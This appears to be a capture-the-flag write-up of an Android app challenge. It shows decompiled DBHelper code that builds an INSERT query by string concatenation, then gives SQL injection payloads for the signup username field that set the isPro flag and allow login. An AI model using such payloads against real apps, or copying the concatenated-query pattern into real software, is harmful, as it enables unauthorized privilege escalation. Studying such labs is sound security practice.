## I will go straight and forward 
1. Starting with androidmanifest.xml
2. Notice that there are 3 activities (login, signup , mainactivity) 
3. By looking at source code of signup class, I found something interesting about SQLi handlers and helpers.

                    User newUser = new User(i, string, string2, editText2.getText().toString(), false, 1, null);
                    dbHelper.addUser(newUser);
                    Toast.makeText(this$0, "User Registered Successfully", 0).show();
                    return;

4. So I took a look at dbhelper and sniped the method used to create the user 

                public final void addUser(User user) throws SQLException {
                    Intrinsics.checkNotNullParameter(user, "user");
                    SQLiteDatabase db = getWritableDatabase();
                    byte[] bytes = user.getPassword().getBytes(Charsets.UTF_8);
                    Intrinsics.checkNotNullExpressionValue(bytes, "this as java.lang.String).getBytes(charset)");
                    String encodedPassword = Base64.encodeToString(bytes, 0);
                    String Username = user.getUsername();
                    byte[] bytes2 = user.getAddress().getBytes(Charsets.UTF_8);
                    Intrinsics.checkNotNullExpressionValue(bytes2, "this as java.lang.String).getBytes(charset)");
                    String encodedAddress = Base64.encodeToString(bytes2, 0);
                    String sql = "INSERT INTO users (username, password, address, isPro) VALUES ('" + Username + "', '" + encodedPassword + "', '" + encodedAddress + "', 0)";
                    db.execSQL(sql);
                    db.close();
                }

5. It take what user pass and make sql query we can modify it to satisfy condition for ispro (that should have value of 1)
6. So in reqister page insert into username field `abood', '', 'foo', 1); --` 
`usename -> abood
password -> none 
email -> foo
ispro -> 1 `
![alt text](image-4.png)
7. Then try to login with username only, it will success 
![alt text](image-5.png)
8. Note if u want to login with username and password u should put password in injected query as base64 encoding like this `abood', 'MTIzNA==', 'foo', 1); --` password is 1234 but in base64
![alt text](image-9.png)